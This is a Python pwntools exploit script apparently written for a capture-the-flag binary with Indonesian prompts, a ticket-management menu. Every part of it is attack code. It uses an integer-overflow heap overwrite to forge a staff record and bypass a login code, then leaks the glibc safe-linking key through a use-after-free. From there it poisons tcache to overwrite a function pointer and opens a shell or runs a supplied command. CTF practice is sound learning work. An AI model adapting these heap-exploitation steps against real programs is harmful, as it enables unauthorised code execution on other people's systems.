#!/usr/bin/env python3
import os
from pwn import *

BIN = args.BIN or ("./chall" if os.path.exists("./chall") else "./bin/chall")
HOST = args.HOST or "127.0.0.1"
PORT = int(args.PORT or 1337)
MAX_RETRY = int(args.RETRY or 8)

context.binary = exe = ELF(BIN, checksec=False)
context.log_level = args.LOG or "info"

KODE = b"LETMEIN"
JUMLAH_ANGGOTA = 683  # 683 * 96 == 65568 -> (short) 32


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(exe.path)


def menu(io, choice):
    io.sendlineafter(b"Pilihan: ", str(choice).encode())


def daftar_rombongan(io):
    menu(io, 1)
    io.sendlineafter(b"Ada berapa orang dalam rombongan kamu? ", str(JUMLAH_ANGGOTA).encode())

    # malloc(32) gives rombongan a 0x30-sized chunk:
    #   rombongan user + 0x20 : petugas chunk header
    #   rombongan user + 0x30 : petugas user data
    io.sendlineafter(b"Nama : ", b"A" * 30)

    # Preserve petugas chunk header: prev_size=0, size=0x41.
    # Send exactly 15 bytes without a newline. fgets(..., 16) returns once the
    # buffer is full, so the next bytes in the stream are consumed by Email.
    io.sendafter(b"NIM  : ", p64(0) + p64(0x41)[:7])

    # petugas_t: nama[8] | panjang_nama(int) | kode_akses[16] | nomor_induk[10]
    petugas = flat(
        b"PETUGAS!",
        p32(8),
        KODE + b"\x00" + b"C" * (16 - len(KODE) - 1),
        b"123456789",
        b"\x00",
    )
    io.sendlineafter(b"Email: ", petugas)

    io.send(b"\n\n\n" * (JUMLAH_ANGGOTA - 1))
    io.recvuntil(b"Rombongan berhasil didaftarkan")


def masuk_panel(io):
    menu(io, 3)
    io.sendlineafter(b"Masukkan kode verifikasi loket: ", KODE)
    io.recvuntil(b"Kode diterima.")


def buat_tiket(io, data):
    menu(io, 1)
    io.sendlineafter(b"Isi tiket: ", data)


def hapus_tiket(io, idx):
    menu(io, 2)
    io.sendlineafter(b"Slot ke berapa yang mau dihapus? ", str(idx).encode())


def edit_tiket(io, idx, data):
    menu(io, 3)
    io.sendlineafter(b"Slot ke berapa yang mau diedit? ", str(idx).encode())
    io.sendlineafter(b"Isi baru: ", data)


def lihat_tiket(io, idx):
    menu(io, 4)
    io.sendlineafter(b"Slot ke berapa yang mau dilihat? ", str(idx).encode())
    io.recvuntil(f"Isi tiket slot {idx}: ".encode())
    return io.recvline(keepends=False)


def run_once():
    io = start()

    daftar_rombongan(io)
    masuk_panel(io)
    log.success("stage 1 ok")

    buat_tiket(io, b"AAAA")  # slot 0, chunk A
    buat_tiket(io, b"BBBB")  # slot 1, chunk B

    # Leak B's safe-linking key, then later poison B itself. This avoids the
    # rare page-boundary case where A and B have different addr >> 12 values.
    hapus_tiket(io, 1)
    leak = lihat_tiket(io, 1)
    heap_key = u64(leak[:8].ljust(8, b"\x00"))
    log.info("safe-linking key = %#x", heap_key)

    fake_chunk = exe.sym["maintenance_mode"] & ~0xf
    offset = exe.sym["maintenance_mode"] - fake_chunk
    win = exe.sym["aktifkan_maintenance_mode"]
    poison = p64(fake_chunk ^ heap_key)

    if b"\n" in poison:
        io.close()
        raise EOFError("poison contains newline; retrying")

    log.info("fake chunk = %#x, offset = %d, win = %#x", fake_chunk, offset, win)

    buat_tiket(io, b"take B")  # slot 2 gets chunk B back
    hapus_tiket(io, 0)         # tcache: A
    hapus_tiket(io, 2)         # tcache: B -> A
    edit_tiket(io, 1, poison)  # UAF write into freed B->fd

    buat_tiket(io, b"reclaim")                 # gets B
    buat_tiket(io, b"A" * offset + p64(win))   # gets fake_chunk
    log.success("stage 2 ok")

    menu(io, 5)
    return io


def exploit():
    last_error = None
    for attempt in range(1, MAX_RETRY + 1):
        try:
            if attempt > 1:
                log.info("retry %d/%d", attempt, MAX_RETRY)
            io = run_once()
            if args.CMD:
                io.sendline(args.CMD.encode())
                print(io.recvall(timeout=2).decode(errors="replace"))
            else:
                io.interactive()
            return
        except EOFError as e:
            last_error = e
            log.warning("attempt %d failed: %s", attempt, e)

    raise last_error


if __name__ == "__main__":
    exploit()
